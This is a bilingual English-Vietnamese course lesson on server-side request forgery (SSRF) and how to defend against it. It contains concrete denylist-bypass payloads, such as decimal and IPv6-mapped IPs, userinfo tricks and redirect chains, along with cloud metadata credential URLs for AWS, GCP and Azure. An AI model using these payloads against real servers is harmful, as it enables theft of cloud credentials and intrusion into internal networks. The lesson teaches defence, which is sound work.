<p><strong>Quick reference — fixes that look safe (but still fail) vs. production-grade fixes:</strong></p>
<table>
  <thead>
    <tr>
      <th>Fix that feels enough (STILL vulnerable)</th>
      <th>How an attacker bypasses it</th>
      <th>Production-grade fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>String denylist blocking <code>127.0.0.1</code>, <code>localhost</code>, <code>169.254.169.254</code></td>
      <td><code>http://2130706433/</code>, <code>http://127.1/</code>, <code>http://2852039166/</code>, <code>http://[::ffff:a9fe:a9fe]/</code></td>
      <td>Parse with <code>new URL()</code>, resolve DNS, validate every IPv4/IPv6 address against full private/link-local CIDR tables (fail-closed)</td>
    </tr>
    <tr>
      <td>Checking hostname with <code>url.startsWith('https://partner.example')</code></td>
      <td><code>https://partner.example.evil.com/</code> or <code>https://partner.example@169.254.169.254/</code></td>
      <td>Parse with <code>new URL()</code>, reject <code>username</code>/<code>password</code>, compare exact <code>parsed.hostname</code> against a <code>Set</code></td>
    </tr>
    <tr>
      <td>Running <code>dns.lookup()</code> to check IP, then calling <code>fetch(url)</code></td>
      <td>DNS Rebinding (TTL=0 flips IP from public on check #1 to <code>169.254.169.254</code> on connect #2)</td>
      <td>Pin the validated IP onto the outbound socket via custom <code>lookup</code> / <code>DnsResolver</code> or use an egress proxy</td>
    </tr>
    <tr>
      <td>Validating initial URL (even with a hostname allowlist) while leaving <code>redirect: 'follow'</code></td>
      <td>An open redirect on an allowlisted partner (<code>https://partner.example/go?next=http://169.254.169.254/...</code>) replies <code>302 Found</code> into metadata</td>
      <td>Block all <code>3xx</code> redirects (<code>Redirect.NEVER</code>), or re-run the full validation + IP pinning on every single hop</td>
    </tr>
    <tr>
      <td>Validating with one URL parser / regex, then passing the raw string to a different HTTP client</td>
      <td>URL parser differential (<code>http://safe.example@169.254.169.254/</code> or <code>http://169.254.169.254&#92;@safe.example/</code>): validator sees <code>safe.example</code> while the client calls <code>169.254.169.254</code></td>
      <td>Parse once with a single strict parser (<code>new URL()</code>), forbid userinfo/backslashes, and pass parsed fields + pinned IP directly to the transport</td>
    </tr>
    <tr>
      <td>Validating IPv4 only, forgetting IPv6</td>
      <td><code>http://[::1]/</code>, <code>http://[fd00::1]/</code>, <code>http://[::ffff:169.254.169.254]/</code>, NAT64 <code>64:ff9b::</code></td>
      <td>Expand IPv6, block loopback/ULA/link-local/multicast, and unwrap IPv4-mapped + NAT64 addresses back through IPv4 rules</td>
    </tr>
    <tr>
      <td>Relying solely on AWS IMDSv2 without fixing SSRF</td>
      <td>Attacker still pivots into internal <code>10.x</code> admin APIs, Redis, Elasticsearch, or performs port scans</td>
      <td>Pair IMDSv2 with application-level <code>safeFetch</code>, internal service auth, and network egress firewall rules</td>
    </tr>
    <tr>
      <td>Returning raw upstream response without size or <code>Content-Type</code> cap</td>
      <td>Attacker serves a 10 GB response (OOM DoS, see <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>) or malicious <code>text/html</code> (XSS)</td>
      <td>Enforce strict timeout, <code>maxBytes</code> streaming abort, and strict <code>Content-Type</code> allowlist</td>
    </tr>
  </tbody>
</table>

<h3>9. What interviewers will ask</h3>
<ol>
  <li><strong>"What is the difference between CSRF and SSRF, and where does SSRF sit in OWASP Top 10:2025?"</strong><br>
  <em>Short answer:</em> In CSRF, the attacker tricks the <em>victim's browser</em> into sending an authenticated request using the victim's cookies. In SSRF (CWE-918), the attacker tricks the <em>backend server</em> into sending requests from inside the private network to targets like Cloud Metadata (<code>169.254.169.254</code>) or internal services behind the firewall. In OWASP Top 10:2025, SSRF was merged into <strong>A01:2025 Broken Access Control</strong> (it was standalone <strong>A10:2021</strong> in the 2021 edition).</li>
  <li><strong>"Our app has a Link Preview feature that must fetch arbitrary public websites, so we cannot hardcode a domain allowlist. How do you defend it against SSRF?"</strong><br>
  <em>Short answer:</em> Combine five controls: (1) allow only <code>https:</code> and port <code>443</code>, rejecting embedded credentials; (2) resolve all A/AAAA DNS records and reject every private/loopback/CGNAT/link-local/IPv6-mapped range; (3) <strong>pin</strong> the verified IP to the outbound socket to stop DNS rebinding; (4) disable automatic 3xx redirects (or re-validate every hop) and cap timeout + response bytes; and (5) isolate the worker behind an egress firewall/proxy while enforcing AWS IMDSv2.</li>
  <li><strong>"What is Blind SSRF, and why does it still matter if the API never returns the fetched response body?"</strong><br>
  <em>Short answer:</em> In Blind SSRF, the server makes the outbound request without showing the response to the caller. Attackers can still confirm internal reachability via Out-of-Band DNS/HTTP callbacks, map open internal ports via timing or error differences, or fire state-changing requests against unauthenticated internal endpoints — so Blind SSRF still requires full allowlist/IP-pinning and egress firewall defenses.</li>
  <li><strong>"How does AWS IMDSv2 differ from IMDSv1, and why is enabling IMDSv2 alone still NOT enough to fix SSRF?"</strong><br>
  <em>Short answer:</em> IMDSv1 answers any plain HTTP <code>GET</code> to <code>169.254.169.254</code>, so a single URL-only GET SSRF steals the EC2 instance's temporary IAM credentials. IMDSv2 enforces a two-step session handshake: first call <code>PUT /latest/api/token</code> with <code>X-aws-ec2-metadata-token-ttl-seconds</code> to get a token, then pass that token in <code>X-aws-ec2-metadata-token</code> on <code>GET</code> requests (plus an IP hop limit, typically 1, to hinder container/proxy forwarding). While IMDSv2 blocks simple GET SSRF against AWS metadata, <strong>it is not enough on its own</strong> because attackers can still pivot via SSRF into internal VPC services, localhost admin panels, Redis, or sibling Docker containers (Demo 1 Case 4), perform Blind SSRF port scans, or still reach IMDSv2 if the app allows custom HTTP method and header injection. Always pair IMDSv2 with application-level SSRF defenses and egress firewalls.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li>Run all four local scripts to observe the exploit, bypasses, hardened defense, and test suite on your own machine:<br>
  <code>node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code><br>
  <code>node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code><br>
  <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code><br>
  <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code></li>
  <li>Open <code>chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code> and locate <code>// TODO (Bai tap Thuc hanh)</code> inside <code>safeFetch</code>.</li>
  <li>Add an optional parameter <code>allowedContentTypes = null</code> (a <code>Set</code> such as <code>new Set(['application/json', 'text/plain'])</code>). Inside <code>enforceResponsePolicy(res)</code> (and the real <code>http/https</code> response handler), read the normalized MIME type from <code>res.headers['content-type']</code> (strip anything after <code>;</code> like <code>; charset=utf-8</code>, lowercase, and trim). If <code>allowedContentTypes</code> is provided and does not contain that MIME type, throw <code>new SsrfBlockedError('UNEXPECTED_CONTENT_TYPE', ...)</code>.</li>
  <li>Open <code>chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code> and add <strong>Test #9</strong> verifying that <code>safeFetch</code> rejects a response returning <code>content-type: text/html; charset=utf-8</code> with error code <code>UNEXPECTED_CONTENT_TYPE</code> when <code>allowedContentTypes: new Set(['application/json'])</code> is set, while allowing <code>application/json; charset=utf-8</code>.</li>
  <li><em>Optional live curl experiment:</em> run <code>node chay/sec-6-1-ssrf/05-lab-http-cuc-bo.mjs</code> in one terminal (<code>127.0.0.1:18561</code> is the vulnerable LabFlow app receiving <code>curl</code>; <code>127.0.0.1:18562</code> is the mock metadata service that gets hit via SSRF), fire the printed <code>curl</code> command in a second terminal to watch <code>:18561</code> leak secrets from <code>:18562</code>, then stop it with <code>Ctrl+C</code>.</li>
</ol>
<p><strong>Done when:</strong> running <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code> reports <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, and <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code> still shows 1 <code>PASS</code> and 7 <code>BLOCK</code> lines.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">SSRF (Server-Side Request Forgery)</span><span class="v">A vulnerability where an attacker forces a backend server to make network requests to unintended internal or cloud destinations on their behalf (CWE-918; OWASP A01:2025).</span></div>
  <div class="kv"><span class="k">IMDS / IMDSv2 (Instance Metadata Service)</span><span class="v">Cloud hypervisor HTTP endpoint at <code>169.254.169.254</code> serving VM configuration and temporary IAM keys; IMDSv2 adds a mandatory <code>PUT</code> session token to block simple GET SSRF.</span></div>
  <div class="kv"><span class="k">Link-local address (169.254.0.0/16)</span><span class="v">Non-routable IPv4 range (RFC 3927) reachable only within the local host/link — invisible from the public Internet, yet reachable by servers inside a cloud VM.</span></div>
  <div class="kv"><span class="k">Allowlist vs. Denylist</span><span class="v">Allowlist explicitly permits only verified protocols, ports, and hosts (safe default); denylist tries to list bad strings and gets bypassed by IP encodings, redirects, and IPv6.</span></div>
  <div class="kv"><span class="k">DNS Rebinding (TOCTOU)</span><span class="v">Time-of-Check to Time-of-Use race where a TTL=0 domain resolves to a public IP during validation and flips to a private/metadata IP when the HTTP client opens the socket.</span></div>
  <div class="kv"><span class="k">IP Pinning</span><span class="v">Forcing the outbound TCP socket to connect directly to the exact IP address already validated during DNS lookup (via custom <code>lookup</code> / <code>DnsResolver</code>), eliminating DNS rebinding.</span></div>
  <div class="kv"><span class="k">Blind SSRF</span><span class="v">SSRF where the server fetches the attacker's URL without returning the response body — still exploitable for OOB detection, port timing scans, and internal state-changing requests.</span></div>
  <div class="kv"><span class="k">Egress Firewall / Proxy</span><span class="v">Network-layer defense that controls and restricts outbound traffic leaving your server subnet, dropping packets aimed at RFC 1918, loopback, and cloud metadata IPs.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>SSRF (CWE-918, merged into <strong>OWASP A01:2025 Broken Access Control</strong>, previously <strong>A10:2021</strong>) lets an outsider abuse your backend's privileged network position to reach <code>169.254.169.254</code> and internal services behind the firewall.</li>
  <li>Never trust string denylists: decimal IPs (<code>2130706433</code>, <code>2852039166</code>), shorthand/hex/octal IPs, IPv4-mapped IPv6 (<code>::ffff:a9fe:a9fe</code>), HTTP 302 redirects, and DNS rebinding bypass them effortlessly.</li>
  <li>When destinations are known, avoid accepting full URLs (use IDs) or enforce a strict exact-match <strong>Hostname Allowlist</strong> with HTTPS-only and port 443.</li>
  <li>When arbitrary public URLs must be fetched, validate <em>every</em> resolved IPv4/IPv6 record against all private/link-local/CGNAT/NAT64 ranges, <strong>pin the verified IP onto the socket</strong>, disable automatic <code>3xx</code> redirects, and cap timeouts and response bytes.</li>
  <li>Defend in depth at the cloud and network layers too: enforce <strong>AWS IMDSv2</strong>, require authentication on internal services, and route untrusted outbound requests through an isolated egress firewall/proxy.</li>
  <li>Lock every SSRF rule with automated regression tests (<code>node --test</code>) and never return raw internal TCP errors back to clients.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">The authoritative reference splitting known-destination allowlists from arbitrary-URL defenses, DNS pinning, and network-layer isolation.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/ssrf" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — SSRF</span><span class="lc-sub">Hands-on interactive labs covering basic SSRF, bypass filters, open redirects, and Blind SSRF out-of-band techniques.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/918.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-918: Server-Side Request Forgery (SSRF)</span><span class="lc-sub">Formal weakness definition, attack patterns, and mitigation taxonomy referenced in CVEs and security audits.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Official 2025 specification showing how SSRF was consolidated into A01:2025 Broken Access Control.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (API7:2023 SSRF)</span><span class="lc-sub">Why modern webhook, microservice, and URL-import APIs remain prime targets for server-side request forgery.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — node:http (custom lookup &amp; timeouts)</span><span class="lc-sub">Reference for http.request options including custom DNS lookup callbacks used for socket IP pinning.</span></span>
</a>
<a class="link-card" href="/courses/cloud-aws">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Course: Cloud Fundamentals (AWS)</span><span class="lc-sub">Read further on EC2 IAM Roles, IMDSv2, VPC subnets, and Security Groups that form Layer 4 and Layer 5 of SSRF defense.</span></span>
</a>
<a class="link-card" href="/courses/network-security">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Course: Network Security &amp; Zero Trust</span><span class="lc-sub">Deepen your understanding of egress firewalls, private subnets, and zero-trust authentication between internal services.</span></span>
</a>
</div>


<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.1 · SSRF và tải file lên</span>
<h2>Khi chính server của bạn biến thành "tay trong" cho kẻ tấn công — SSRF, Cloud Metadata và phòng thủ nhiều lớp</h2>
<p class="lead">Xuyên suốt Chương 5 (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF</a>, <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">CORS</a> và <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking</a>), mọi đòn tấn công đều nhắm vào <em>trình duyệt của người dùng</em>. Chương 6 xoay ống kính thẳng về phía <em>máy chủ backend của bạn</em>. Chuyện gì xảy ra khi API Node.js hay Spring Boot của bạn nhận một URL từ người dùng — để tạo thẻ xem trước liên kết (<em>link preview</em>), nhập ảnh đại diện từ link, xuất file PDF hay gọi <strong>webhook</strong> (<em>địa chỉ gọi ngược nhận thông báo tự động</em>) — rồi hồn nhiên chạy <code>fetch(url)</code>? Kẻ tấn công có thể mượn tay server của bạn đi gõ cửa những địa chỉ mà Internet công cộng không bao giờ chạm tới được: cổng siêu dữ liệu đám mây <strong>Cloud Metadata</strong> (<code>169.254.169.254</code>), trang quản trị nội bộ, Redis và các microservice nằm kín bên trong. Lỗ hổng đó là <strong>SSRF — Server-Side Request Forgery</strong> (<em>giả mạo yêu cầu phía máy chủ</em>), mang mã <strong>CWE-918</strong>, trong <strong>OWASP Top 10:2025</strong> đã được gộp vào <strong>A01:2025 Broken Access Control</strong> (<em>kiểm soát truy cập hỏng</em> — trước đây đứng riêng ở <strong>A10:2021 Server-Side Request Forgery</strong>), đồng thời nằm ở vị trí <strong>API7:2023</strong> trong OWASP API Security Top 10. Trong bài này, bạn sẽ tận mắt xem SSRF đánh cắp khoá IAM đám mây và cấu hình nội bộ giả lập, vượt qua danh sách đen bằng IP biến thể, chuyển hướng HTTP 302 và <strong>DNS Rebinding</strong> (<em>đổi ánh xạ tên miền giữa chừng</em>), tự tay xây dựng bộ <code>safeFetch</code> chuẩn production bằng danh sách trắng + ghim IP trên Node.js (kèm mẫu bảo vệ minh hoạ bên Spring Boot), và khoá chặt bằng 8 test hồi quy tự động.</p>

<div class="callout warn"><strong>Luật đạo đức đi trước:</strong> mọi màn khai thác SSRF, bẫy chuyển hướng và thăm dò metadata trong bài này đều chạy hoàn toàn trong tiến trình Node.js cục bộ hoặc trên <code>127.0.0.1</code> của chính máy bạn. Tuyệt đối không thử thăm dò <code>169.254.169.254</code>, dải IP nội bộ hay endpoint webhook trên tài khoản cloud của người khác, hệ thống trường học hoặc VPS của bạn học khi chưa có giấy phép bằng văn bản.</div>

<h3>1. SSRF là gì — học từ con số 0 qua hình ảnh đời thường</h3>
<p>Hãy bắt đầu bằng một hình ảnh rất đời thường. Tưởng tượng một toà nhà công ty bảo mật nghiêm ngặt có hàng rào thép và cửa kính khoá vân tay bao quanh. Người lạ đứng ngoài vỉa hè không thể nào đi thẳng vào phòng máy chủ nội bộ hay mở tủ chìa khoá tổng của toà nhà — lớp tường rào bảo vệ vòng ngoài chặn họ đứng khựng lại. Thế nhưng bên trong sảnh lại có một anh lễ tân rất nhiệt tình, trên cổ đeo sẵn thẻ từ tổng đi được khắp các phòng. Giờ giả sử toà nhà khoét một khe nhận giấy trên tấm kính mặt tiền kèm tấm biển: <em>"Hãy ghi địa chỉ phòng bất kỳ lên mảnh giấy, nhét vào khe, anh lễ tân sẽ đi tới phòng đó, photo toàn bộ tài liệu trên bàn rồi đưa ra cho bạn."</em></p>
<p>Kẻ lạ mặt đứng ngoài vỉa hè chẳng cần phá cửa kính làm gì. Hắn chỉ việc nguệch ngoạc dòng chữ <em>"Tủ Chìa Khoá Tổng — Phòng 169-254"</em> lên mảnh giấy rồi nhét vào khe. Anh lễ tân — vốn đang đứng <strong>bên trong</strong> vòng bảo vệ tin cậy — ngoan ngoãn bước tới, dùng chính đặc quyền thẻ từ của mình mở tủ và mang chùm chìa khoá tổng đưa thẳng ra ngoài cho kẻ lạ.</p>
<p>Trên web, máy chủ backend của bạn chính là anh lễ tân đó, tường lửa <strong>VPC</strong> (<em>Virtual Private Cloud — mạng đám mây riêng ảo</em>) hay luật <code>ufw</code> trên VPS là hàng rào thép, còn <strong>SSRF (Server-Side Request Forgery — giả mạo yêu cầu phía máy chủ)</strong> là chiêu ép máy chủ của bạn gửi yêu cầu HTTP (hoặc giao thức mạng khác) tới một đích ngoài ý muốn do kẻ tấn công chỉ định. Bởi vì gói tin xuất phát từ <em>bên trong</em> vị trí mạng của máy chủ, nên tường lửa vòng ngoài, AWS Security Group, mạng nội bộ Docker và các cổng lắng nghe cục bộ (<code>127.0.0.1</code>) đều tin tưởng và mở cửa đón nó.</p>

<p><strong>Lập trình viên thường vô tình tạo ra SSRF ở đâu trong đồ án nhóm ở trường (SWP391), khi đi thực tập OJT và trên sản phẩm thật?</strong> Gần như lúc nào cũng nằm ở những tính năng hoàn toàn bình thường, quen thuộc hằng ngày:</p>
<ul>
  <li><strong>Link Preview (thẻ xem trước đường link):</strong> giống Discord, Slack, Facebook hay tính năng "đính kèm tài liệu hướng dẫn" của LabFlow — người dùng dán một URL vào ô nhập, backend của bạn tự đi tải trang đó về để đọc thẻ <code>&lt;title&gt;</code> và ảnh bìa OpenGraph.</li>
  <li><strong>Import from URL (nhập dữ liệu từ đường link):</strong> "Tải ảnh đại diện từ URL", "Nhập bảng CSV/JSON từ link ngoài" hoặc "Lấy ảnh bìa khoá học từ máy chủ khác" (chúng ta sẽ ghép nối tiếp với phần bảo mật tải file lên ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</li>
  <li><strong>Webhook do người dùng cấu hình:</strong> một nhóm đăng ký URL nhận thông báo (<code>https://team-bot.example/webhook</code>) để server của bạn tự gửi <code>POST</code> mỗi khi có sinh viên đặt phòng lab hoặc thanh toán xong.</li>
  <li><strong>Worker xuất HTML sang PDF / chụp ảnh màn hình:</strong> dùng Puppeteer, Playwright hay <code>wkhtmltopdf</code> để dựng hoá đơn/báo cáo từ HTML có chứa dữ liệu người dùng nhập như <code>&lt;img src="http://169.254.169.254/..."&gt;</code> hoặc thẻ <code>&lt;iframe&gt;</code>.</li>
  <li><strong>Proxy API và bộ nén/đổi kích thước ảnh ở backend:</strong> các tuyến như <code>GET /api/image-proxy?url=...</code> viết ra để né lỗi CORS ở trình duyệt hoặc resize ảnh từ nguồn ngoài.</li>
</ul>

<p><strong>Nếu một bạn sinh viên hỏi: "Redis, PostgreSQL và trang admin nội bộ của em chỉ lắng nghe trên <code>127.0.0.1</code> hoặc mạng Docker riêng — không có IP công khai thì ai ngoài Internet chạm vào được?"</strong> Giả định đó <em>chỉ đúng</em> chừng nào không có chỗ nào bên trong server đi gọi hộ URL chưa kiểm soát. Ngay khoảnh khắc container Express hay Spring Boot của bạn mở một endpoint gọi thẳng <code>fetch(req.body.url)</code>, toàn bộ dịch vụ mà container đó nhìn thấy — cổng loopback trên máy chủ, các container anh em trong mạng Docker, dải mạng riêng VPC và dịch vụ siêu dữ liệu cloud — đều bị phơi bày thông qua chính ứng dụng của bạn!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đường đi thẳng bị chặn</span><span class="lz-d">Kẻ tấn công từ Internet công cộng không thể gọi thẳng tới <code>169.254.169.254</code> hay <code>10.0.1.25:8080</code> — tường lửa cloud lập tức huỷ gói tin.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kẻ xấu gửi URL giăng bẫy</span><span class="lz-d">Kẻ tấn công gọi endpoint công khai của LabFlow <code>POST /api/fetch-preview</code> kèm thân gói <code>{"url":"http://169.254.169.254/..."}</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Server đi lấy hộ từ bên trong</span><span class="lz-d">Backend LabFlow đứng <em>trong</em> vùng mạng tin cậy và chạy <code>fetch(url)</code>. Đích nội bộ thấy IP tin cậy của server nên trả <code>200 OK</code> kèm bí mật.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Bí mật lộ ra ngoài (hoặc đổi trạng thái)</span><span class="lz-d">Với SSRF cơ bản, server trả thẳng nội dung vừa lấy trong phản hồi preview. Kể cả khi server giấu nội dung (<strong>Blind SSRF</strong> — SSRF mù), hành động đổi trạng thái nội bộ hay thời gian phản hồi cổng vẫn lộ thông tin.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-1-ssrf-a1.webp" alt="Cơ chế SSRF vượt qua tường lửa mạng: kẻ tấn công bên ngoài không thể chạm trực tiếp vào kho Cloud Metadata hay cơ sở dữ liệu nội bộ, nên gửi URL giăng bẫy tới web server nằm bên trong tường lửa để server đi lấy bí mật nội bộ hộ rồi trả ra ngoài."></p>
<p><em>Hình trên:</em> mô hình cốt lõi của SSRF. Chú ý mũi tên đứt nét màu đỏ bắn thẳng từ kẻ tấn công bị tường lửa chặn dội ngược lại, trong khi mũi tên đi qua cánh cửa web công khai nhờ server tin cậy đứng bên trong đi mở khoá hộ rồi mang bí mật ra ngoài.</p>

<p><strong>Đừng nhầm SSRF với CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) hay CORS (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>).</strong> Ba chữ viết tắt nhìn na ná nhau nên nhà tuyển dụng rất thích hỏi phân biệt:</p>
<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th>CSRF (Bài 5.1)</th>
      <th>Cấu hình CORS sai (Bài 5.2)</th>
      <th>SSRF (Bài này)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Ai là bên gửi request giả mạo?</td>
      <td><strong>Trình duyệt của nạn nhân</strong></td>
      <td><strong>Trình duyệt của nạn nhân</strong> (JS trên trang kẻ xấu)</td>
      <td>Chính <strong>máy chủ backend của bạn</strong></td>
    </tr>
    <tr>
      <td>Lợi dụng lòng tin của ai?</td>
      <td>Cookie phiên đăng nhập đang lưu trong trình duyệt</td>
      <td>Việc nới lỏng chính sách cùng nguồn gốc (SOP) ở trình duyệt</td>
      <td><strong>Vị trí mạng</strong> của máy chủ bên trong VPC / localhost / cloud</td>
    </tr>
    <tr>
      <td>Mục tiêu chính</td>
      <td>Thao tác web đã đăng nhập (chuyển tiền, xoá lịch đặt phòng)</td>
      <td>Đọc trộm dữ liệu JSON riêng tư từ API</td>
      <td>Cloud Metadata (<code>169.254.169.254</code>), API quản trị nội bộ, Redis, dịch vụ Docker/VPC</td>
    </tr>
    <tr>
      <td>Token CSRF / <code>SameSite</code> có chặn được không?</td>
      <td>Có</td>
      <td>Một phần (với cookie liên trang)</td>
      <td><strong>Không</strong> — trình duyệt đâu phải bên đi tấn công, server của bạn mới là bên gọi!</td>
    </tr>
    <tr>
      <td>Cách phòng thủ chính</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code> + token CSRF</td>
      <td>Danh sách trắng <code>Origin</code> khớp chính xác + <code>Vary: Origin</code></td>
      <td>Danh sách trắng đích + kiểm DNS kèm ghim IP + tắt redirect + IMDSv2 + tường lửa egress</td>
    </tr>
  </tbody>
</table>

<h3>2. Metadata cloud 169.254.169.254 và xâm nhập mạng nội bộ — nhìn tận mắt trên máy bạn</h3>
<p>Tại sao kỹ sư bảo mật hễ nghe chữ "SSRF" là lập tức thốt lên con số <code>169.254.169.254</code>? Bởi vì trên các nền tảng đám mây lớn (AWS, Google Cloud, Azure, DigitalOcean, Alibaba Cloud, Oracle Cloud), <code>169.254.169.254</code> là địa chỉ của <strong>Instance Metadata Service — IMDS</strong> (<em>dịch vụ siêu dữ liệu máy ảo</em>).</p>
<p>Hãy bóc tách từ con số 0. Dải IP <code>169.254.0.0/16</code> là khối địa chỉ <strong>link-local</strong> (<em>liên kết nội hạt</em>, theo chuẩn RFC 3927) đặc biệt mà các bộ định tuyến <em>không bao giờ</em> chuyển tiếp ra Internet công cộng. Khi backend của bạn chạy trên một máy ảo đám mây (như máy chủ AWS EC2), lớp ảo hoá (<em>hypervisor</em>) của nhà cung cấp cloud sẽ tự đón các gói HTTP gửi từ bên trong máy ảo tới <code>http://169.254.169.254</code> rồi trả về thông tin cấu hình của chính máy ảo đó: vùng triển khai (<em>region</em>), card mạng, kịch bản khởi động (<code>user-data</code> — nơi nhiều lập trình viên bất cẩn nhét cả mật khẩu cơ sở dữ liệu vào!), và nguy hiểm nhất là <strong>thông tin xác thực IAM Role tạm thời</strong> (<em>Identity and Access Management — quản lý định danh và phân quyền</em>, gồm <code>AccessKeyId</code>, <code>SecretAccessKey</code>, <code>Token</code>).</p>
<p>Bình thường, các bộ SDK đám mây tự đọc cặp khoá tạm này để bạn khỏi phải ghi cứng khoá AWS vào tệp <code>.env</code> (một thói quen tốt bạn sẽ học sâu hơn ở Chương 7 và khoá <a href="/courses/cloud-aws">Cloud Fundamentals (AWS)</a>). Mặt trái đáng sợ là <strong>bất kỳ lỗ hổng SSRF nào trên máy ảo đó</strong> cũng có thể hỏi xin <code>169.254.169.254</code> đúng bộ khoá IAM ấy — biến một lỗi nhỏ ở tính năng "xem trước link" thành thảm hoạ lộ sạch bucket S3, cơ sở dữ liệu hay thậm chí toàn bộ tài khoản cloud!</p>

<p>So sánh cách các nền tảng cloud lớn bảo vệ (hoặc từng bỏ ngỏ) dịch vụ metadata của họ, cùng những mục tiêu thật trên VPS tự vận hành:</p>
<table>
  <thead>
    <tr>
      <th>Môi trường</th>
      <th>Đích Metadata / Nội bộ</th>
      <th>Yêu cầu Header / Giao thức</th>
      <th>Vì sao GET SSRF đơn giản ăn hay bị chặn</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>AWS EC2 (IMDSv1)</strong></td>
      <td><code>http://169.254.169.254/latest/meta-data/iam/security-credentials/&lt;role&gt;</code></td>
      <td>Không cần gì — chỉ một lệnh HTTP <code>GET</code> thuần</td>
      <td><strong>Dính đòn ngay</strong> với một yêu cầu GET SSRF đơn giản (chính là cơ chế trong sự cố Capital One năm 2019).</td>
    </tr>
    <tr>
      <td><strong>AWS EC2 (IMDSv2)</strong></td>
      <td>Bước 1: <code>PUT /latest/api/token</code> kèm <code>X-aws-ec2-metadata-token-ttl-seconds</code><br>Bước 2: <code>GET /latest/meta-data/...</code> kèm <code>X-aws-ec2-metadata-token</code></td>
      <td>Bắt tay phiên 2 bước + header riêng + giới hạn bước nhảy IP (<em>hop limit</em>) cấu hình được</td>
      <td><strong>Chặn được GET SSRF đơn giản</strong> vì kẻ xấu chỉ kiểm soát URL trong <code>fetch(url)</code> không thể gửi lệnh <code>PUT</code> kèm header tuỳ chỉnh rồi lấy token dùng lại.</td>
    </tr>
    <tr>
      <td><strong>Google Cloud (GCP)</strong></td>
      <td><code>http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token</code> (phân giải ra <code>169.254.169.254</code>)</td>
      <td>Bắt buộc có header <code>Metadata-Flavor: Google</code></td>
      <td>Chặn SSRF chỉ kiểm soát URL, trừ khi kẻ tấn công còn chèn được cả HTTP request header tuỳ ý.</td>
    </tr>
    <tr>
      <td><strong>Microsoft Azure</strong></td>
      <td><code>http://169.254.169.254/metadata/identity/oauth2/token?api-version=...</code></td>
      <td>Bắt buộc có header <code>Metadata: true</code></td>
      <td>Chặn SSRF chỉ kiểm soát URL, trừ khi lộ thêm lỗi chèn header.</td>
    </tr>
    <tr>
      <td><strong>VPS sinh viên / Docker Compose</strong></td>
      <td><code>http://127.0.0.1:&lt;port&gt;</code>, dịch vụ nội bộ (<code>10.x</code>, <code>172.16–31.x</code>, <code>192.168.x</code>), tên dịch vụ container anh em (<code>redis:6379</code>, <code>minio:9000</code>)</td>
      <td>Thường <strong>không hề có xác thực</strong> trên các cổng health/admin/metrics nội bộ</td>
      <td><strong>Vẫn dính đòn nặng</strong> dù không dùng chút AWS nào! Các dịch vụ nội bộ hay mặc định tin mọi kết nối đến từ mạng riêng.</td>
    </tr>
  </tbody>
</table>

